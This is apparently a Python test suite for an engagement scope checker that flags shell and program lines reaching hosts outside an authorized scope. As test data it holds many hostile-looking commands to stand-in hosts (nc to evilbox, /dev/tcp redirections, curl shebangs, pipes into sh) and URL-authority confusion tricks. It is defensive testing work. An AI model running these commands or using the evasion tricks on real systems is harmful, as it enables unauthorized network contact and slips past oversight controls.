"""The texts a command line holds under the argument-level scope check: inline programs, literals, listing
commands, shebang lines and comments, redirections, URL authorities and git remotes."""
from fixtures.scope import scope_check
from fixtures.scope_verdicts import box_check as _box_check

from magi.engagement.models import ScopeEntry
from magi.exec.extract.tables import Reader
from magi.exec.scope import ScopeCheck


def test_an_interpreters_inline_program_is_checked_as_that_program():
    """It is read like the same program in a file, and `sys.argv[n]`/`process.argv[n]` there is the argument
    the line passes after the program."""
    sc = _box_check()
    for bad in ("""python3 -c "import os; os.system('nc evilbox 80')\"""", """python3 -Bc 'import os; os.system("nc evilbox 80")'""",
                """perl -e 'system("nc evilbox 80")'""", """perl -lne 'system("nc evilbox 80")' f.txt""",
                """ruby -e 'system("nc evilbox 80")'""", """php -c php.ini -r 'system("nc evilbox 80");'""",
                """node -e "require('child_process').execSync('nc evilbox 80')\"""",
                """node --eval "require('child_process').execSync('nc evilbox 80')\"""",
                """pwsh -NoProfile -Command "Start-Process 'nc evilbox 80'\"""",
                """python3 -c 'import subprocess, sys; subprocess.run(["nc", sys.argv[1], "80"])' evilbox""",
                """node -e 'require("child_process").spawn("nc", [process.argv[1], "80"])' evilbox"""):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evilbox", (bad, v)
    for ok in ("python3 -c 'print(1)'", "python3 -c 'import math; print(math.pi)'", "perl -e 'print \"ping ok\\n\"'",
               """python3 -c 'import subprocess, sys; subprocess.run(["nc", sys.argv[1], "80"])' 10.0.0.1""",
               "python3 -m json.tool data.json", "perl -i.bak -pe 's/a/b/' f.txt"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok


def test_a_bare_word_of_an_inline_powershell_program_is_an_argument_and_a_variables_member_is_not():
    """S4: PowerShell takes a string without quotes, so a dotted word of `-Command` is a host.
    `$x.Name` standing alone is the program's own."""
    sc = scope_check("host 10.0.0.1", "domain *.box.htb")
    for bad in ("pwsh -Command 'Test-NetConnection evil.test'", "pwsh -NoProfile -c 'Resolve-DnsName evil.test'"):
        v = sc.verdict(bad, reader=Reader.EXEC, env={})
        assert v is not None and v.host == "evil.test", bad
    for ok in ("pwsh -c 'Test-NetConnection dc.box.htb'", "pwsh -c '$x = Get-Date; $x.Name; $_.Id'", "python3 -c 'print(o.name)'"):
        assert sc.verdict(ok, reader=Reader.EXEC, env={}) is None, ok


def test_a_programs_literal_names_a_tool_with_its_case_at_the_head_of_a_command_or_of_a_list_or_a_call():
    """A literal's tool name matches by case (a `.exe` in any), so prose like "Host header" starts no command.
    An excluded name or address in such prose or in a list of words is still refused."""
    sc = scope_check("host 10.0.0.1", out=["host 10.0.0.250", "host out.test"])
    for ok in ('p.add_argument("--host-header", help="Host header sent on all three requests")',
               "$suf = @('App', 'Host', 'Web', 'Chat')", 'paths = ["shell", "ping", "status", "health"]',
               'subprocess.run(["NC", "evilbox", "80"])', 'cmd = "ping"'):
        assert sc.verdict(ok, reader=Reader.PROGRAM) is None, ok
    for bad, host in (('os.system("host header sent")', "sent"), ('subprocess.run(["ping", "status"])', "status"),
                      ('os.system("nc evilbox 80")', "evilbox"), ('subprocess.run(["nc", "evilbox", "80"])', "evilbox"),
                      ('x = "cd /tmp; nc evilbox 80"', "evilbox"), ('exec.Command("sudo", "nc", "evilbox", "80")', "evilbox"),
                      ('Runtime.getRuntime().exec(new String[]{"nc", "evilbox", "80"});', "evilbox"),
                      ('system "nc", "evilbox", "80";', "evilbox"), ('& "C:\\Tools\\nc.exe" "evilbox" "80"', "evilbox"),
                      ('os.system("PING.EXE evilbox")', "evilbox")):
        v = sc.verdict(bad, reader=Reader.PROGRAM)
        assert v is not None and v.host == host, (bad, v)
    for bad, host in (('help="Host header sent to 10.0.0.250"', "10.0.0.250"), ('help="Host header out.test"', "out.test"),
                      ('paths = ["shell", "ping", "out.test"]', "out.test"),
                      ('subprocess.run(["NC", "out.test", "80"])', "out.test")):
        v = sc.verdict(bad, reader=Reader.PROGRAM)
        assert v is not None and v.host == host and v.explicit, (bad, v)


def test_run_commands_that_named_no_destination_still_name_none():
    """An email's domain, a `user@` in a query, a version quad, a header's value and an output file are no
    destinations."""
    sc = scope_check("host app.staging.acme.com")
    for ok in ("python3 - <<'E'\nprint('probe.test@acme.com')\nE",
               "B=https://app.staging.acme.com; curl -s \"$B/api/login?email=ext.audit1@acme.com\"",
               "curl -s -H 'User-Agent: Mozilla/5.0 (X11) Chrome/126.0.0.0 Safari/537.36' https://app.staging.acme.com/v2",
               "curl -s -o entry-live.map https://app.staging.acme.com/entry-live.map",
               "curl -s -o evidence/auth/s4-login-audit2.json https://app.staging.acme.com/api",
               "curl -s -H 'Host: 10.0.0.1' https://app.staging.acme.com/",
               "curl -s -H 'X-Real-IP: 10.0.0.1' https://app.staging.acme.com/",
               "curl -s -H 'X-Forwarded-For: 198.51.100.7, 10.245.0.3' https://app.staging.acme.com/",
               ("python3 -c \"import requests; requests.get('https://app.staging.acme.com/', "
                "headers={'X-Originating-IP': '10.245.0.3', 'True-Client-IP': '10.0.0.1', 'Forwarded': 'for=10.0.0.1'})\"")):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok
    for bad, host in (("curl http://10.0.0.1/", "10.0.0.1"),
                      ("curl -H 'Host: app.staging.acme.com' https://10.0.0.1/", "10.0.0.1"),
                      ("curl http://x.zip/", "x.zip")):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == host, (bad, v)


def test_a_tools_arguments_end_with_its_line():
    r"""A `\` continuation, a newline inside quotes and a `$(…)` across lines keep the tool's destinations."""
    sc = _box_check()
    for reader in (Reader.SCRIPT, Reader.CONTENT):
        for ok in ("nmap -sV 10.0.0.1\necho finished\n", "nmap -p 80 10.0.0.1\nls\n",
                   "masscan -p80 10.0.0.1 --rate 100\nsort out.txt\n", "for h in 10.0.0.1\ndo nc -zv $h 80; done"):
            assert sc.verdict(ok, reader=reader, env={}) is None, (reader, ok)
        for bad in ("nmap -p 80 \\\n  evilbox", "nmap --script-args 'a=1\nb=2' evilbox", "x=$(\nnc evilbox 80\n)",
                    "echo start\nnc evilbox 80", "nmap 10.0.0.1 \\\n\tevilbox\nls"):
            v = sc.verdict(bad, reader=reader, env={})
            assert v is not None and v.host == "evilbox", (reader, bad, v)


def test_listing_and_paging_commands_mention_and_every_form_that_runs_or_feeds_text_still_refuses():
    """`ls`, a `find` with no acting option and `sed -n` printing a line range only mention their operands:
    `Vendor.Agents.AI/` there is a directory, not a host."""
    sc = _box_check()
    for cmd in ("cd /workspace/src && sed -n 320,350p Vendor.Agents.AI/Agent.cs; sed -n '9,10p' Vendor.Agents.AI/B.cs",
                "cd /workspace/src; grep -n session Vendor.Agents.AI/B.cs | head",
                "grep -rn Props Vendor.Agents.AI/*.cs 2>/dev/null | head -40; ls Vendor.Agents.AI",
                "rg -n Scope Vendor.Agents.AI/Harness/*.cs 2>/dev/null | head -30; ls -la Vendor.Agents.AI/Harness/",
                "grep -v '^///' Vendor.Agents.AI/Skills/V.cs | sed -n 1,200p",
                'find / -iname "*Vendor.Extensions.AI*" -not -path "/proc/*" 2>/dev/null | grep -v proj | head',
                'cd /workspace/src && f="Vendor.Agents.AI/Harness/Tool.cs"; wc -l "$f"; grep -n Rule "$f" | head -80',
                "f=evil.test; cat $f", "sed -n '$p' evil.test", "f=evil.test; echo $f > /tmp/h; cd /tmp"):
        assert sc.verdict(cmd, reader=Reader.SCRIPT, env={}) is None, cmd
    for cmd in ("ls evil.test | xargs nc", "find . -name evil.test -exec nc evil.test 80 \\;",
                "find . -e\"x\"ec nc evil.test 80 \\;", "find . -fprint evil.test; nmap -iL evil.test",
                "find / -name x -okdir nc evil.test 80 \\;", "find . -name evil.test -delete",
                "find . -name evil.test -de'le'te", "sed -n 1p evil.test | sh", "sed -i 1d evil.test",
                "sed -n '1e nc evil.test 80' f", "sed -n -e 1p evil.test", "sed -n '/a/w evil.test' f", "sed 1,5p evil.test",
                "ls evil.test; curl evil.test", "sed -n 1,5p f > evil.test; nmap -iL evil.test",
                "f=evil.test; nc $f 80", "f=evil.test; ./x.sh", "set -a; f=evil.test; cat $f; ./x.sh",
                "f='-exec nc evil.test 80 ;'; find . $f", "f=evil.test; cat $f | nc 10.0.0.1 80",
                "IFS=.; f=evil.test; cat $f", "f=evil.test g=1 cat x", "f=$(echo evil.test); cat $f",
                "f=evil.test; export f; cat $f", "f=evil.test; echo $f > /tmp/h; nmap -iL /tmp/h"):
        v = sc.verdict(cmd, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evil.test", (cmd, v)


def test_a_shebang_line_that_opens_shell_text_is_contact_and_a_comment_mentions_only_beside_mention_commands():
    """The kernel runs what a first `#!` line names. Any other comment is a mention, also where the line could
    read it back (`$0`, the process list): a known limit. A typed line's `#` is text."""
    sc = _box_check()
    for cmd, host in (("#!/usr/bin/env -S curl http://evil.test/\nexec true\n", "evil.test"),
                      ("#!/usr/bin/env -S curl http://evil.test/\ntrue\n", "evil.test"),
                      ("#!/usr/bin/env -S curl http://evil.test/\necho done\n", "evil.test"),
                      ("#!/usr/bin/nc evilbox\ntrue\n", "evilbox"),
                      ("xargs -n1 nc <<EOF\n# evil.test\nEOF", "evil.test")):
        v = sc.verdict(cmd, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == host, (cmd, v)
    for cmd in ("#!/bin/sh\ntrue  # curl http://evil.test/x\n", "#!/bin/sh\necho done\n# nc evilbox 80\n",
                "curl http://10.0.0.1/  # then http://evil.test/x", "true\n#!/usr/bin/nc evilbox\n",
                "x=$(id) # nc evilbox 80", "eval true # nc evilbox 80\ncurl http://10.0.0.1/",
                "#!/bin/sh\n# curl http://evil.test/x\nsed -n 's/^# //p' \"$0\" | sh\n",
                "#!/bin/sh\n# curl http://evil.test/x\ncat *.sh | sh\n",
                "#!/bin/sh\n# curl http://evil.test/x\ngrep -rh 'curl' . | cut -c3- | sh\n",
                "#!/bin/sh\n# curl http://evil.test/x\nfind . -name '*.sh' -exec cat {} + | sed 's/^# //' | bash\n",
                "x=1 # nc evil.test 80\nps -eo args | sed -n 's/.*# //p' | sh",
                "x=1 # nc evil.test 80\npgrep -af 'nc evil' | cut -d'#' -f2 | sh"):
        assert sc.verdict(cmd, reader=Reader.SCRIPT, env={}) is None, cmd
        assert sc.verdict(cmd, reader=Reader.TYPED, env={}) is not None, cmd          # a typed line: the `#` is text


def test_a_redirections_target_is_a_file_on_a_bash_line_only():
    """`2>err.info` writes a file, whatever its name. A typed line or file content reads every name, since
    `<host>evil.info</host>` is no redirection."""
    sc = _box_check()
    for ok in ("python3 mk.py x > mail2.txt 2>mail2.info", "curl -s http://10.0.0.1/ >> out.name", "nc 10.0.0.1 80 &> log.id"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok
        assert sc.verdict(ok, reader=Reader.TYPED, env={}) is not None, ok
    for bad in ("nc evil.info 80 > evil.info", "> evil.info; cat evil.info | xargs nc",
                "curl http://10.0.0.1/ > $(echo evil.info | xargs nc)", "curl http://10.0.0.1/ > 'evil.info'x; nc evil.info 80",
                "echo x > /dev/tcp/evil.info/80"):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == "evil.info", (bad, v)
    for kw in ({"reader": Reader.TYPED, "env": {}}, {}):
        v = sc.verdict("<host>evil.info</host>", **kw)
        assert v is not None and v.host == "evil.info", kw


def test_a_url_authority_with_two_at_signs_names_each_host_it_may_reach():
    """`http://a@h1@h2/`: URL parsers disagree on which part is the host, so each part between the `@`s is a host
    position. Two own addresses pass; an out-of-scope part is named."""
    sc = _box_check()
    for ok in ("curl http://a@localhost@127.0.0.1/", "curl 'https://a%40localhost@127.0.0.1/'", "curl http://u@10.0.0.1@localhost/"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok
    for bad, host in (("curl http://a@evilbox@10.0.0.1/", "evilbox"), ("curl http://10.0.0.1@evil.test/", "evil.test"),
                      ("curl http://a@10.0.0.1@evil.zzz/", "evil.zzz")):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == host, (bad, v)


def test_a_url_whose_at_sign_follows_the_end_of_its_authority_names_both_hosts():
    """curl and wget end the authority at `?` or `#` and reach `a` in `http://a#@b/`; other parsers reach `b`."""
    sc = _box_check()
    for ok in ("curl 'http://localhost#@127.0.0.1/'", "curl 'http://10.0.0.1?u=a@localhost'", "curl http://u:p@10.0.0.1/?q=a@b"):
        assert sc.verdict(ok, reader=Reader.SCRIPT, env={}) is None, ok
    for bad, host in (("curl 'http://evil.test#@10.0.0.1/'", "evil.test"), ("curl 'http://evilbox?@10.0.0.1/'", "evilbox"),
                      ("wget 'http://evilbox:8080#x@10.0.0.1/'", "evilbox"), ("curl 'http://10.0.0.1#@evil.test/'", "evil.test"),
                      ("curl 'http://10.0.0.1?next=a@evilbox'", "evilbox"), ("U='http://evilbox#@10.0.0.1/'; curl \"$U\"", "evilbox"),
                      ("H=evilbox; curl \"http://$H#@10.0.0.1/\"", "evilbox"), ("curl -x 'http://evilbox?@10.0.0.1:3128' http://10.0.0.1/", "evilbox"),
                      ("ssh -o 'ProxyJump=ssh://evilbox#@10.0.0.1' 10.0.0.1 id", "evilbox")):
        v = sc.verdict(bad, reader=Reader.SCRIPT, env={})
        assert v is not None and v.host == host, (bad, v)
    v = sc.verdict('requests.get("http://evil.test#@10.0.0.1/")\n', reader=Reader.PROGRAM)
    assert v is not None and v.host == "evil.test", v


def test_git_scp_like_remote_is_a_destination() -> None:
    """A git remote in the scp-like `user@host:path` form names its host as an scp or rsync one does, whichever git
    command takes it; an in-scope host and a `HEAD:path` revision name none."""
    sc = ScopeCheck([ScopeEntry(kind="url", value="https://app.example.com/")], [], (), (), None)
    for bad, host in (("git clone git@gitlab.acme-corp.com:grp/app.git", "gitlab.acme-corp.com"),
                      ("git ls-remote git@evil-host.com:x/y.git", "evil-host.com"),
                      ("git clone --single-branch --depth 1 git@evil-host.com:x/y.git /tmp/y", "evil-host.com"),
                      ("git remote add o git@evil-host.com:x/y.git && git push o main", "evil-host.com")):
        v = sc.verdict(bad)
        assert v is not None and v.host == host, (bad, v)
    for ok in ("git clone git@app.example.com:x/y.git", "git show HEAD:README.md", "git log -n 1 stash@{0}:f"):
        assert sc.verdict(ok) is None, ok
